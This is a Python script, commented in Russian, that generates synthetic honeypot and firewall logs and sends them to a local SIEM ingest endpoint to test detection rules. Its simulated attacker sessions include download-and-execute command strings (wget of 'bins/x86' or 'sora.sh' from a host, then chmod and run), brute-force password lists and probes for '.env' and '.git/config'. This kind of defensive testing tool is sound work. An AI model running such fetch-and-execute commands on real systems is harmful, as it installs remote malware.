#!/usr/bin/env python3
"""Генератор фейковых логов сенсора для локальной проверки SIEM.

Шлёт в /api/ingest записи в том же формате, что настоящий агент:
сырые строки Cowrie/Angie/auth/nftables + служебные события.

  python3 tools/fake_logs.py --url http://127.0.0.1:8000 --token TOKEN [--scenario all|noise]

Только стандартная библиотека (работает на любом python3 ≥ 3.6).
"""
import argparse
import os
import json
import random
import time
import urllib.request
import uuid
from datetime import datetime, timedelta, timezone

# Публичные адреса из документационных/реальных диапазонов разных стран — чтобы GeoIP что-то показал
IPS = {
    "brute": "45.148.10.82",     # NL
    "scan": "162.142.125.10",    # US (Censys)
    "web": "103.152.220.44",     # азиатский хостинг
    "multi": "61.177.172.140",   # CN
    "admin": "193.32.162.15",
}


def now_iso(dt=None):
    return (dt or datetime.now(timezone.utc)).isoformat().replace("+00:00", "Z")


def cowrie(eventid, ip, session, **kw):
    rec = {"eventid": eventid, "src_ip": ip, "session": session, "timestamp": now_iso(), "sensor": "fake"}
    rec.update(kw)
    return {"source": "cowrie", "line": json.dumps(rec)}


def angie(ip, method, uri, status, ua="Mozilla/5.0 (fake)", body="-"):
    rec = {"ts": now_iso(), "ip": ip, "port": random.randint(30000, 60000), "server_port": 80,
           "method": method, "uri": uri, "status": status, "ua": ua, "body": body, "host": "portal"}
    return {"source": "angie", "line": json.dumps(rec)}


def nft(ip, port):
    msg = ("SOCLAB-NEW IN=eth0 OUT= MAC=00:00 SRC=%s DST=203.0.113.10 LEN=44 TOS=0x00 PREC=0x00 "
           "TTL=241 ID=54321 PROTO=TCP SPT=%d DPT=%d WINDOW=1024 RES=0x00 SYN URGP=0") % (ip, random.randint(1024, 65000), port)
    return {"source": "nftables", "data": {"MESSAGE": msg, "__REALTIME_TIMESTAMP": str(int(time.time() * 1e6))}}


def auth(ip, user):
    return {"source": "auth", "line": "%s sensor sshd[1234]: Failed publickey for invalid user %s from %s port 51515 ssh2"
            % (now_iso(), user, ip)}


def system(event):
    return {"source": "system", "data": {"event": event, "ts": now_iso()}}


def scenario_all():
    """Набор, который должен вызвать срабатывание всех стартовых правил."""
    recs = [system("sensor_started")]
    # 1. Сканирование портов
    for p in [21, 22, 23, 25, 80, 110, 143, 443, 445, 3306, 3389, 5432, 8080, 8443]:
        recs.append(nft(IPS["scan"], p))
    # 2. Брутфорс → успешный вход → разведка → загрузка
    s = uuid.uuid4().hex[:12]
    recs.append(cowrie("cowrie.session.connect", IPS["brute"], s, protocol="ssh", src_port=40222, dst_port=2222))
    recs.append(cowrie("cowrie.client.version", IPS["brute"], s, version="SSH-2.0-libssh2_1.9.0"))
    for pw in ["123", "qwerty1", "root", "toor", "admin1", "passw0rd"]:
        recs.append(cowrie("cowrie.login.failed", IPS["brute"], s, username="root", password=pw))
    recs.append(cowrie("cowrie.login.success", IPS["brute"], s, username="root", password="123456"))
    for cmd in ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "whoami",
                "cd /tmp; wget http://198.51.100.7/bins/x86; chmod +x x86; ./x86"]:
        recs.append(cowrie("cowrie.command.input", IPS["brute"], s, input=cmd))
    recs.append(cowrie("cowrie.session.file_download", IPS["brute"], s, url="http://198.51.100.7/bins/x86",
                       shasum="9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
                       outfile="var/lib/cowrie/downloads/9f86d0", size=4))
    recs.append(cowrie("cowrie.session.closed", IPS["brute"], s, duration=12.3))
    # 3. Веб-разведка
    for uri, st in [("/", 200), ("/.env", 200), ("/.git/config", 200), ("/wp-login.php", 200),
                    ("/phpmyadmin/", 200), ("/backup.zip", 200), ("/nonexistent", 404)]:
        recs.append(angie(IPS["web"], "GET", uri, st, ua="Mozilla/5.00 (Nikto/2.5.0)"))
    for i in range(6):
        recs.append(angie(IPS["web"], "POST", "/wp-login.php", 200, body="log=admin&pwd=admin%d&wp-submit=Log+In" % i))
    # 4. Многовекторная: тот же IP и в Telnet, и в веб
    s2 = uuid.uuid4().hex[:12]
    recs.append(cowrie("cowrie.session.connect", IPS["multi"], s2, protocol="telnet", src_port=5555, dst_port=2223))
    recs.append(cowrie("cowrie.login.failed", IPS["multi"], s2, username="admin", password="admin"))
    recs.append(angie(IPS["multi"], "GET", "/admin", 200, ua="curl/8.5.0"))
    # 5. Попытки в служебный SSH
    for u in ["oracle", "ubuntu", "test"]:
        recs.append(auth(IPS["admin"], u))
    return recs


def scenario_noise(n=50):
    """Фоновый шум: случайные подключения и неудачные входы."""
    recs = []
    for _ in range(n):
        ip = "%d.%d.%d.%d" % (random.choice([5, 31, 45, 89, 91, 103, 185, 194]), random.randint(1, 254),
                              random.randint(1, 254), random.randint(1, 254))
        s = uuid.uuid4().hex[:12]
        recs.append(cowrie("cowrie.session.connect", ip, s, protocol=random.choice(["ssh", "telnet"])))
        recs.append(cowrie("cowrie.login.failed", ip, s, username=random.choice(["root", "admin", "user"]),
                           password=random.choice(["123456", "password", "1234", "admin"])))
    return recs


def random_ip():
    return "%d.%d.%d.%d" % (random.choice([5, 31, 45, 61, 77, 89, 91, 103, 112, 118, 177, 181, 185, 190, 194, 200, 212, 222]),
                            random.randint(1, 254), random.randint(1, 254), random.randint(1, 254))


def live_attack():
    """Один «бот» целиком: подбор → вход → разведка → загрузка (со случайного IP)."""
    ip, s = random_ip(), uuid.uuid4().hex[:12]
    recs = [cowrie("cowrie.session.connect", ip, s, protocol=random.choice(["ssh", "telnet"]))]
    for pw in random.sample(["1234", "root", "toor", "admin", "pass", "12345", "qwerty", "000000"], 6):
        recs.append(cowrie("cowrie.login.failed", ip, s, username="root", password=pw))
    if random.random() < 0.7:
        recs.append(cowrie("cowrie.login.success", ip, s, username="root", password="123456"))
        recs.append(cowrie("cowrie.command.input", ip, s, input="uname -a; cat /proc/cpuinfo | grep name | wc -l"))
        if random.random() < 0.6:
            h = uuid.uuid4().hex + uuid.uuid4().hex
            url = "http://%s/bins/%s" % (random_ip(), random.choice(["x86", "arm7", "mips", "sora.sh"]))
            recs.append(cowrie("cowrie.command.input", ip, s, input="cd /tmp; wget %s; chmod 777 *; ./x86" % url))
            recs.append(cowrie("cowrie.session.file_download", ip, s, url=url, shasum=h, outfile="dl/" + h))
    return recs


def live_noise():
    """Фон: сканеры портов, одиночные попытки входа, веб-запросы."""
    ip = random_ip()
    kind = random.random()
    if kind < 0.4:
        return [nft(ip, random.choice([22, 23, 80, 443, 3389, 5900, 8080, 6379, 445, 21]))]
    if kind < 0.75:
        s = uuid.uuid4().hex[:12]
        return [cowrie("cowrie.session.connect", ip, s, protocol="ssh"),
                cowrie("cowrie.login.failed", ip, s, username=random.choice(["root", "admin", "ubnt", "user"]),
                       password=random.choice(["123456", "admin", "1234", "password"]))]
    return [angie(ip, "GET", random.choice(["/", "/.env", "/wp-login.php", "/robots.txt", "/favicon.ico", "/.git/config"]),
                  random.choice([200, 404]), ua=random.choice(["Mozilla/5.0 zgrab/0.x", "curl/7.88", "python-requests/2.31"]))]


def post(url, token, records, sensor="sensor-fake"):
    body = json.dumps({"sensor": sensor, "records": records}).encode()
    req = urllib.request.Request(url.rstrip("/") + "/api/ingest", data=body, method="POST",
                                 headers={"Content-Type": "application/json", "X-Ingest-Token": token})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read())


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8000")
    ap.add_argument("--token", default=os.getenv("INGEST_TOKEN"))
    ap.add_argument("--scenario", default="all", choices=["all", "noise", "heartbeat", "live"])
    ap.add_argument("--batch", type=int, default=20, help="размер пачки")
    ap.add_argument("--delay", type=float, default=0.3, help="пауза между пачками, с")
    a = ap.parse_args()
    if not a.token:
        ap.error("Укажите INGEST_TOKEN или --token")
    if a.scenario == "live":
        # Бесконечная имитация интернета для демо интерфейса: фон каждые ~2 с, «бот» раз в ~30 с
        for _ in range(30):  # SIEM может ещё стартовать — ждём до минуты
            try:
                post(a.url, a.token, [system("sensor_started")], sensor="sensor-demo")
                break
            except Exception:
                time.sleep(2)
        n = 0
        while True:
            recs = [r for _ in range(random.randint(1, 4)) for r in live_noise()]
            recs.append({"source": "system", "data": {"event": "heartbeat", "baits_up": True, "ts": now_iso()}})
            if n % 15 == 5:
                recs += live_attack()
            try:
                post(a.url, a.token, recs, sensor="sensor-demo")
            except Exception as e:
                print("ошибка:", e)
            n += 1
            time.sleep(2)
    if a.scenario == "heartbeat":
        recs = [{"source": "system", "data": {"event": "heartbeat", "baits_up": True, "ts": now_iso()}}]
    else:
        recs = scenario_all() if a.scenario == "all" else scenario_noise()
    total = 0
    for i in range(0, len(recs), a.batch):
        res = post(a.url, a.token, recs[i:i + a.batch])
        total += res.get("accepted", 0)
        print("пачка %d: %s" % (i // a.batch + 1, res))
        time.sleep(a.delay)
    print("Отправлено записей: %d, принято событий: %d" % (len(recs), total))


if __name__ == "__main__":
    main()
